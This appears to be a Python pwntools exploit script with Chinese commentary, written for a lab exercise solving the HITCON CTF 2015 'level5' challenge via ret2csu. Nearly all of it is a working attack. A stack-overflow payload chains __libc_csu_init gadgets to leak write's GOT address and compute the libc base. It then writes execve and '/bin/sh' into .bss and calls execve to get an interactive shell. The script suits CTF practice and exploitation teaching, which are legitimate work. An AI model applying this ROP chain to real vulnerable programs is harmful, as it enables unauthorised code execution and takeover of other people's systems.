#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
实验 2A 附加题 - ret2csu (HITCON CTF 2015 level5)
靶机: level5 (x86-64, NX enabled, No PIE, No Canary, Partial RELRO)

为什么需要 ret2csu:
    x86-64 前 6 个参数走 rdi/rsi/rdx/rcx/r8/r9, 而这个小程序里找不到
    pop rdi; ret / pop rsi; ret / pop rdx; ret 这一整套 gadget,
    想调用 write(fd, buf, len) 这种三参数函数就没法传参。
    但 gcc 默认会编进 __libc_csu_init, 它自带两段"万能代码":

      0x40061a: pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret
      0x400600: mov rdx, r13
                mov rsi, r14
                mov edi, r15d
                call qword ptr [r12 + rbx*8]
      0x40060d: add rbx, 1
      0x400611: cmp rbx, rbp
      0x400614: jne 0x400600
      0x400616: add rsp, 8
      0x40061a: pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret

    把两段接起来, 就等于一个"任意函数 + 前三个参数"的调用器。

三个必须理解的设计:
    1) rbx = 0, rbp = 1 —— 让 call 之后的 cmp rbx,rbp 相等, 不跳回 0x400600 死循环;
    2) r12 指向"存放函数指针的内存"(GOT 表项), 因为指令是 call [r12+rbx*8], 是间址调用;
    3) 调用返回后从 0x400616 继续: add rsp,8 + 6 个 pop = 0x38 (56) 字节的填充,
       之后才是"下一个真正的返回地址"(本题是 main, 用于重新触发漏洞)。

利用三步(与 ret2libc3 的"多段式"同构):
    ① write(1, write_got, 8) 泄露 write 真实地址 -> 算 libc 基址, 回到 main
    ② read(0, bss, 16) 把 execve 地址 + "/bin/sh" 写进 .bss, 回到 main
    ③ execve(bss, bss+8, 0) 拿 shell

    注意用 execve 而不是 system: glibc 的 system 内部有 movaps, 要求栈 16 字节对齐,
    手工 ROP 很容易因对齐问题崩溃。
"""
from pwn import *

context(arch='amd64', os='linux', log_level='debug')

elf  = ELF('./level5')
libc = ELF('/lib/x86_64-linux-gnu/libc.so.6', checksec=False)

csu_end   = 0x40061a        # pop rbx/rbp/r12/r13/r14/r15; ret
csu_front = 0x400600        # mov rdx,r13; mov rsi,r14; mov edi,r15d; call [r12+rbx*8]

write_got = elf.got['write']
read_got  = elf.got['read']
main_addr = elf.symbols['main']
bss_base  = elf.bss()

log.info('write_got=%#x read_got=%#x main=%#x bss=%#x' % (write_got, read_got, main_addr, bss_base))


def csu(rbx, rbp, r12, r13, r14, r15, last):
    """构造一次 csu 调用: 调用 [r12+rbx*8](r15d, r14, r13), 之后返回到 last"""
    payload  = b'a' * 0x80              # vulnerable_function 的 buf
    payload += b'b' * 8                 # 覆盖 saved rbp (内容无所谓)
    payload += p64(csu_end)             # 跳到第一段: pop 六个寄存器
    payload += p64(rbx) + p64(rbp) + p64(r12) + p64(r13) + p64(r14) + p64(r15)
    payload += p64(csu_front)           # 跳到第二段: 装参数并 call
    payload += b'a' * 0x38              # call 返回后 add rsp,8 + 6 个 pop 消耗的 56 字节
    payload += p64(last)                # 真正的下一个返回地址
    return payload


p = process('./level5')

# ---------- 第一步: 泄露 write 的真实地址 ----------
p.recvuntil(b'Hello, World\n')
p.send(csu(0, 1, write_got, 8, write_got, 1, main_addr))   # write(1, write_got, 8)
write_addr = u64(p.recv(8))
libc_base  = write_addr - libc.symbols['write']
execve     = libc_base + libc.symbols['execve']
log.success('write@libc = %#x  libc_base = %#x  execve = %#x' % (write_addr, libc_base, execve))

# ---------- 第二步: 把 execve 地址和 /bin/sh 写进 .bss ----------
p.recvuntil(b'Hello, World\n')
p.send(csu(0, 1, read_got, 16, bss_base, 0, main_addr))    # read(0, bss, 16)
p.send(p64(execve) + b'/bin/sh\x00')                       # 16 字节: 指针 + 字符串

# ---------- 第三步: execve("/bin/sh", NULL, NULL) ----------
p.recvuntil(b'Hello, World\n')
p.send(csu(0, 1, bss_base, 0, 0, bss_base + 8, main_addr))
# 说明: r12 = bss        -> call [bss], 该地址处存着 execve 的地址(上一步写入)
#       r13 = 0          -> rdx = 0,  envp = NULL
#       r14 = 0          -> rsi = 0,  argv = NULL (Linux 接受空 argv)
#       r15 = bss + 8    -> edi = "/bin/sh" 的地址, path
#       最后一项 last 随便给, execve 成功就不会返回

p.interactive()
